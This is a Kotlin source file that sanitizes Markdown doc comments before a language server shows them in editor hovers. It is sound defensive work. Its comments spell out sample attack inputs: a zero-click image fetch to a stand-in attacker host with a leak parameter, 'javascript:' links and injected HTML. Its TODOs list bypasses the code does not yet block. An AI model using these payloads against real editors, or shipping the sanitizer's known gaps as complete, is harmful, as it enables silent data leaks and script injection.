package xdl.lsp

import xdl.text.DocMarkdownSpans

/**
 * [text] with the forms neutralized by which a `///` doc could fetch a resource, run a script or inject HTML. An editor
 * renders the doc as Markdown, in a hover or in the documentation of a completion item. A doc is text that the author
 * of a schema or of a preset writes. Left as written, `![](https://attacker/x.png?leak=…)` makes the editor fetch a URL
 * when a developer hovers the name or selects the item, with no click. In some clients, `[x](javascript:…)` runs a
 * script and `<img src=…>` injects HTML.
 *
 * The policy holds in prose, and not in a code span or a closed fenced block, where Markdown shows the text as
 * written. Its rules:
 *
 * - A `<` becomes `&lt;` and a `>` becomes `&gt;`, so that no HTML tag forms.
 * - A link keeps a destination of the scheme `http`, `https` or `mailto`, or one with no scheme that is not
 *   protocol-relative ([isAllowedLinkDest]). Any other link becomes its label, as text. This covers
 *   `javascript:`, `data:`, `vbscript:`, `command:`, `file:`, a protocol-relative `//host`, and a scheme with
 *   whitespace or control characters in it.
 * - An inline image becomes its alt text, as text, whatever its scheme. An editor fetches a remote image with no
 *   click, and an image adds nothing to the hover of a name.
 * - A link reference definition becomes text, so that no reference-style link or image resolves to it. It is a
 *   `[label]: dest` at the start of a line, whose label closes on that line.
 * - A doc reference, `[Name]` or `[display][Name]`, stays as written, and [DocLinks.linkify] makes it a link to its
 *   target. The function denies an author's `file:` link, and not the `file:` links of the language server, which
 *   [DocLinks.linkify] adds after this pass.
 *
 * The policy holds for the text passed to this function, and for no other doc.
 *
 * It reads the text with the walk of [DocMarkdownSpans], under the span rules by which [xdl.text.DocReferenceScanner]
 * finds a reference. A region that it reads as opaque then holds no reference either
 * (`docs/specs/xdls-doc-references.md` §4). A text with no `<` or `>`, no link, no image, no definition and no
 * unclosed fence comes out unchanged.
 *
 * Deliberate: the pass applies the policy itself, and does not leave it to the Markdown policy of each client. LSP's
 * `MarkupContent` carries no trust flag, and each client applies a policy of its own. An example is the
 * `markdown.isTrusted` option of vscode-languageclient. It is false by default (its `client.ts`), and the client then
 * refuses a `command:` link.
 *
 * TODO: Sanitize the label of a link whose destination is kept. Today the function copies such a link whole. An
 * image, raw HTML or a link of another scheme in its label then reaches the editor, as in
 * `[![a](https://attacker/x.png)](https://ok)` or `[[x](javascript:alert(1))](https://ok)`. In CommonMark 0.31.2, the
 * inner link takes precedence, and the text of a link may hold an image (§6.3).
 *
 * TODO: Decode the character references of a destination before reading its scheme (CommonMark 0.31.2 §2.5). Today
 * the function keeps `&#106;avascript:`, `javascript&#58;`, `javascript&colon;` and a `//host` spelled with character
 * references. A CommonMark renderer reads them as `javascript:` links and as a link to the host.
 *
 * TODO: Neutralize a link reference definition inside a list item, and one whose label runs onto the next line
 * (CommonMark 0.31.2 §4.7). Today the function keeps both, and a reference-style link or image resolves to them. With
 * `- [r]: https://attacker/ref.png`, `![b][r]` reaches the editor as a remote image, fetched with no click.
 *
 * TODO: Link in the hover a doc reference at the start of a line before a `:` where the line is not a link reference
 * definition (CommonMark 0.31.2 §4.7), as in `[Foo]: the main root`. Today the function neutralizes it as a link
 * reference definition, so the hover shows it as text where every other feature resolves it.
 */
fun sanitizeDocMarkdown(text: String): String {
    if (text.isEmpty()) return text
    val out = StringBuilder(text.length + 16)
    DocMarkdownSpans.walk(
        text,
        // Besides the regions that Markdown shows as written, the walk reports an inline link or image as opaque,
        // and `appendOpaque` rewrites it.
        onOpaque = { start, end -> appendOpaque(out, text, start, end) },
        onProse = { i, end, lineStart, precedingBackslashes ->
            when {
                text[i] == '<' -> out.append("&lt;")
                text[i] == '>' -> out.append("&gt;")
                // This arm escapes the `[` of a link reference definition, so that its line is text and no reference
                // resolves to it. A `[` that the author escaped is text already.
                lineStart && text[i] == '[' && !DocMarkdownSpans.isEscaped(precedingBackslashes) &&
                    isRefDefStart(text, i, end) -> out.append("\\[")
                else -> out.append(text[i])
            }
            1
        },
    )
    return out.toString()
}

/**
 * Appends the opaque region of [text] from [start] to before [end] to [out], with an inline link or image rewritten by
 * the policy of [sanitizeDocMarkdown].
 */
private fun appendOpaque(out: StringBuilder, text: String, start: Int, end: Int) {
    // `linkSplit` splits no region of a fence or of a blank line, since such a region ends with its `\n`. The exception
    // is the last line of the text in an unclosed fence. When that line has the shape of a link, this function rewrites
    // it as a link, although Markdown shows it as written. The rewrite changes what the line shows, and makes nothing
    // active.
    val parts = linkSplit(text, start, end)
    when {
        parts == null -> out.append(text, start, end)
        parts.image -> appendInert(out, text, parts.labelStart, parts.labelEnd)
        isAllowedLinkDest(text.substring(parts.destStart, parts.destEnd)) -> out.append(text, start, end)
        else -> appendInert(out, text, parts.labelStart, parts.labelEnd)
    }
}

/** The offsets of the label and of the destination of an inline link or image ([linkSplit]). */
private class LinkParts(
    val image: Boolean,
    val labelStart: Int,
    val labelEnd: Int,
    val destStart: Int,
    val destEnd: Int,
)

/**
 * The parts of the inline link or image `(!)?[label](destination)` that spans from [start] to before [end], or null
 * when the region is not one. The region is one that the walk read as an inline link or image, or the last line of an
 * unclosed fence ([appendOpaque]).
 */
private fun linkSplit(text: String, start: Int, end: Int): LinkParts? {
    if (text[end - 1] != ')') return null
    var p = start
    val image = text[p] == '!'
    if (image) p++
    if (p >= end || text[p] != '[') return null
    val labelStart = p + 1
    val labelEnd = matchingBracket(text, p, end)
    if (labelEnd < 0 || labelEnd + 1 >= end || text[labelEnd + 1] != '(') return null
    // The walk ends an inline link at the `)` of its destination, which is the last character of the region.
    return LinkParts(image, labelStart, labelEnd, labelEnd + 2, end - 1)
}

/**
 * The index of the `]` that closes the `[` at [open], before [end], or -1.
 *
 * Deliberate: it and [codeSpanEnd] repeat the label matching of [DocMarkdownSpans], since `:xdl-text` keeps that
 * matching `internal`.
 */
private fun matchingBracket(text: String, open: Int, end: Int): Int {
    var depth = 1
    var j = open + 1
    while (j < end) {
        when (text[j]) {
            '\\' -> j += 2
            '`' -> j = codeSpanEnd(text, j, end)
            '[' -> { depth++; j++ }
            ']' -> { depth--; if (depth == 0) return j; j++ }
            else -> j++
        }
    }
    return -1
}

/**
 * The index after the code span that opens at [at] (CommonMark 0.31.2 §6.1). With no run of backticks of its length
 * to close it, it is the index after the opening run.
 */
private fun codeSpanEnd(text: String, at: Int, end: Int): Int {
    var run = 0
    var j = at
    while (j < end && text[j] == '`') { run++; j++ }
    var k = j
    while (k < end) {
        if (text[k] != '`') { k++; continue }
        var r = 0
        var m = k
        while (m < end && text[m] == '`') { r++; m++ }
        if (r == run) return m
        k = m
    }
    return j
}

private val ALLOWED_SCHEMES = setOf("http", "https", "mailto")

/**
 * Whether [sanitizeDocMarkdown] keeps the link destination [dest], by the link rule of its policy. It rejects a
 * protocol-relative destination, `//host`, which would fetch from a network host. It drops each ASCII whitespace and
 * control character ([isAsciiControlOrSpace]) before it reads the scheme, so that `java\tscript:` and ` javascript:`
 * read as `javascript:`.
 *
 * It reads an HTML character reference as written, and does not decode it (see the `TODO` about character references
 * at [sanitizeDocMarkdown]).
 * Each of `&#106;avascript:` and `javascript&#58;` reads as a destination with no scheme. The first has a `#` before
 * its `:`, and the second has no `:`. `&#47;&#47;host` does not start with `//`.
 */
private fun isAllowedLinkDest(dest: String): Boolean {
    var s = dest.trim()
    if (s.length >= 2 && s[0] == '<' && s[s.length - 1] == '>') s = s.substring(1, s.length - 1)
    val norm = buildString(s.length) { for (ch in s) if (!isAsciiControlOrSpace(ch)) append(ch) }
    if (norm.isEmpty()) return true
    val colon = norm.indexOf(':')
    if (colon > 0) {
        val slash = norm.indexOf('/')
        val hash = norm.indexOf('#')
        val q = norm.indexOf('?')
        val isScheme = (slash < 0 || colon < slash) && (hash < 0 || colon < hash) && (q < 0 || colon < q)
        if (isScheme) return norm.substring(0, colon).lowercase() in ALLOWED_SCHEMES
    }
    return !norm.startsWith("//")
}

private fun isAsciiControlOrSpace(ch: Char): Boolean = ch.code <= 0x20 || ch.code == 0x7f

/**
 * Appends the part of [text] from [from] to before [to] to [out], with each character escaped that could form a link,
 * an image or an HTML tag. The range is the label of a link whose destination is dropped, or the alt text of an image.
 */
private fun appendInert(out: StringBuilder, text: String, from: Int, to: Int) {
    var i = from
    while (i < to) {
        when (val c = text[i]) {
            '<' -> out.append("&lt;")
            '>' -> out.append("&gt;")
            '[' -> out.append("\\[")
            ']' -> out.append("\\]")
            '\\' -> out.append("\\\\")
            else -> out.append(c)
        }
        i++
    }
}

/**
 * Whether the `[` at [i], at the start of a line, opens a link reference definition. It does when the first unescaped
 * `]` of the line, with no `[` before it, is followed by a `:`. It reads only the line of [i], and returns false for
 * a definition whose label runs onto the next line (see the `TODO`s of [sanitizeDocMarkdown]).
 */
private fun isRefDefStart(text: String, i: Int, end: Int): Boolean {
    var j = i + 1
    while (j < end && text[j] != '\n') {
        when (text[j]) {
            '\\' -> j += 2
            '[' -> return false
            ']' -> return j + 1 < end && text[j + 1] == ':'
            else -> j++
        }
    }
    return false
}
